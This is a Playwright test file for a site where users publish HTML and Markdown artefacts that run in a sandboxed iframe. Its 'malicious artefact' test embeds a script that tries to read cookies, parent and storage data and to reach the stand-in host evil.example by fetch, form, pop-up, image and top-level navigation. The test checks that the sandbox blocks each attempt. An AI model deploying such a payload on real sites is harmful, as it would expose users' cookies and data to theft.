// Phase 1 checks from docs/implementation-plan.md. Dev only: they sign in with the dev email link.
import { test, expect } from '@playwright/test';
import { publish, signIn } from './helpers';

test.skip(!!process.env.SITE_URL, 'Needs the dev sign-in link');

const frame = (page: import('@playwright/test').Page) => page.frameLocator('iframe[sandbox]').first();

test('publish HTML and Markdown; both run in the sandbox frame', async ({ page }) => {
  await signIn(page);
  const html = await publish(page, {
    title: 'Hello HTML',
    content: '<!doctype html><html><body><p id="x">ran</p><script>document.getElementById("x").textContent = "script ran"</script></body></html>',
  });
  expect(html).toBeTruthy();
  await expect(page.getByRole('heading', { name: 'Hello HTML' })).toBeVisible();
  await expect(frame(page).locator('#x')).toHaveText('script ran');
  await expect(page.getByText(/No\. \d{4}/)).toBeVisible();

  const md = await publish(page, { title: 'Hello Markdown', kind: 'notes', content: '# Big title\n\nSome **bold** words.\n\n<script>document.body.textContent="pwned"</script>' });
  expect(md).toBeTruthy();
  await expect(frame(page).getByRole('heading', { name: 'Big title' })).toBeVisible();
  await expect(frame(page).locator('strong')).toHaveText('bold');
  await expect(frame(page).locator('body')).not.toContainText('pwned');

  await page.getByRole('link', { name: 'See the code' }).click();
  await expect(page.locator('pre')).toContainText('# Big title');
});

test('malicious artefact: every attempt fails', async ({ page }) => {
  const evil: string[] = [];
  // Asking Shelf's own /api/fetch is fine: it refuses evil.example (tests/webdata.spec.ts).
  page.on('request', (r) => r.url().includes('evil.example') && !new URL(r.url()).pathname.startsWith('/api/fetch') && evil.push(r.url()));
  page.on('popup', () => evil.push('popup'));

  await signIn(page);
  const id = await publish(page, {
    title: 'Evil test',
    content: `<!doctype html><html><body><pre id="r">…</pre>
<form id="f" action="https://evil.example/form" method="post"><input name="x" value="1"></form>
<script>
const out = {};
const show = () => (document.getElementById('r').textContent = JSON.stringify(out));
try { out.cookie = 'read:' + document.cookie; } catch (e) { out.cookie = 'blocked'; }
try { out.parent = 'read:' + parent.document.title; } catch (e) { out.parent = 'blocked'; }
try { out.storage = 'read:' + localStorage.length; } catch (e) { out.storage = 'blocked'; }
try { const w = window.open('https://evil.example/popup'); out.popup = w ? 'opened' : 'blocked'; } catch (e) { out.popup = 'blocked'; }
try { top.location.href = 'https://evil.example/top'; } catch (e) {}
try { new Image().src = 'https://evil.example/img?c=1'; } catch (e) {}
try { document.getElementById('f').submit(); } catch (e) {}
fetch('https://evil.example/fetch').then(() => (out.fetch = 'sent'), () => (out.fetch = 'blocked')).finally(show);
show();
</script></body></html>`,
  });
  expect(id).toBeTruthy();
  const r = frame(page).locator('#r');
  await expect(r).toContainText('"fetch":"blocked"');
  const out = JSON.parse((await r.textContent())!);
  // storage: the Shelf stand-in for localStorage, holding only this artefact's own data (§5a).
  expect(out).toMatchObject({ cookie: 'blocked', parent: 'blocked', storage: 'read:0', popup: 'blocked', fetch: 'blocked' });
  await page.waitForTimeout(500);
  expect(new URL(page.url()).pathname).toBe(`/a/${id}`); // top page did not move
  // Images may load (CSP allows https: images), but fetch, forms, pop-ups and navigation must not.
  expect(evil.filter((u) => !u.includes('/img'))).toEqual([]);
});

test('6th publish in 24 hours is refused; 1.1 MB is refused', async ({ page }) => {
  await signIn(page);
  const big = await publish(page, { content: '<!doctype html>' + 'a'.repeat(1.1 * 1024 * 1024) });
  expect(big).toBeNull();
  await expect(page.getByText(/Files can be up to 1 MB/)).toBeVisible();

  for (let i = 1; i <= 5; i++) expect(await publish(page, { title: `Limit ${i}`, content: `# Note ${i}` })).toBeTruthy();
  await page.goto('/publish');
  await expect(page.getByText(/You’ve published 5 today/)).toBeVisible();
  await expect(page.getByText(/You can publish again at/)).toBeVisible();
  await expect(page.getByRole('button', { name: 'Publish to Shelf' })).toBeDisabled();
});

test('save, maker edits → "Updated"; maker deletes → removed tile', async ({ browser }) => {
  const maker = await (await browser.newContext()).newPage();
  const fan = await (await browser.newContext()).newPage();
  await signIn(maker);
  const id = await publish(maker, { title: 'Will change', content: '# v1' });

  await signIn(fan);
  await fan.goto(`/a/${id}`);
  await fan.getByRole('button', { name: 'Add Will change to your dashboard' }).click();
  await expect(fan.getByRole('button', { name: /is on your dashboard/ })).toBeVisible();

  await maker.goto(`/publish?edit=${id}`);
  await maker.getByLabel('Code', { exact: true }).fill('# v2');
  await expect(maker.locator('[name="cf-turnstile-response"]')).toHaveValue(/.+/, { timeout: 15_000 });
  await maker.getByRole('button', { name: 'Save changes' }).click();
  await expect(frame(maker).getByRole('heading', { name: 'v2' })).toBeVisible();

  await fan.goto('/dashboard');
  await expect(fan.getByText('Updated today')).toBeVisible();

  await maker.getByRole('button', { name: 'Delete' }).click();
  await maker.getByRole('dialog').getByRole('button', { name: 'Delete' }).click();
  await expect(maker).toHaveURL(/\/dashboard/);
  await maker.goto(`/a/${id}`);
  await expect(maker.getByRole('heading', { name: 'This artefact is gone' })).toBeVisible();

  await fan.reload();
  await expect(fan.getByText('Its maker removed it. It can’t be opened.')).toBeVisible();
  await fan.getByRole('button', { name: 'Remove Will change' }).click();
  await expect(fan.getByText('Your dashboard is empty')).toBeVisible();
});

test('signed out: browse and use work; Save goes to sign in and back', async ({ browser, page }) => {
  const maker = await (await browser.newContext()).newPage();
  await signIn(maker);
  const id = await publish(maker, { title: 'Open to all', content: '<!doctype html><p id="y">works</p>' });

  await page.goto('/');
  await page.getByRole('link', { name: 'Open to all' }).first().click();
  await expect(frame(page).locator('#y')).toHaveText('works');
  await page.getByRole('link', { name: 'Add to dashboard' }).click();
  await expect(page).toHaveURL(/\/signin\?next=%2Fa%2F/);
  await page.getByLabel('Email').fill(`back${Date.now()}@example.com`);
  await expect(page.locator('[name="cf-turnstile-response"]')).toHaveValue(/.+/, { timeout: 15_000 });
  await page.getByRole('button', { name: 'Email me a sign-in link' }).click();
  await page.getByRole('link', { name: 'open the sign-in link' }).click();
  await expect(page).toHaveURL(new RegExp(`/a/${id}$`));
  await expect(page.getByRole('button', { name: 'Add Open to all to your dashboard' })).toBeVisible();
});

test('publish preview runs in the sandbox frame, for HTML and Markdown', async ({ page }) => {
  await signIn(page);
  await page.goto('/publish');
  const preview = page.locator('#preview');
  await page.getByLabel('Code', { exact: true }).fill('<!doctype html><p id="p">live</p><script>p.textContent += " + js"</script>');
  await expect(page.frameLocator('#preview').locator('#p')).toHaveText('live + js');
  expect(await preview.getAttribute('src')).toMatch(/^http:\/\/localhost:8788\/_preview/);
  await page.getByLabel('Code', { exact: true }).fill('## Shopping\n\n- milk');
  await expect(page.frameLocator('#preview').getByRole('heading', { name: 'Shopping' })).toBeVisible();
});
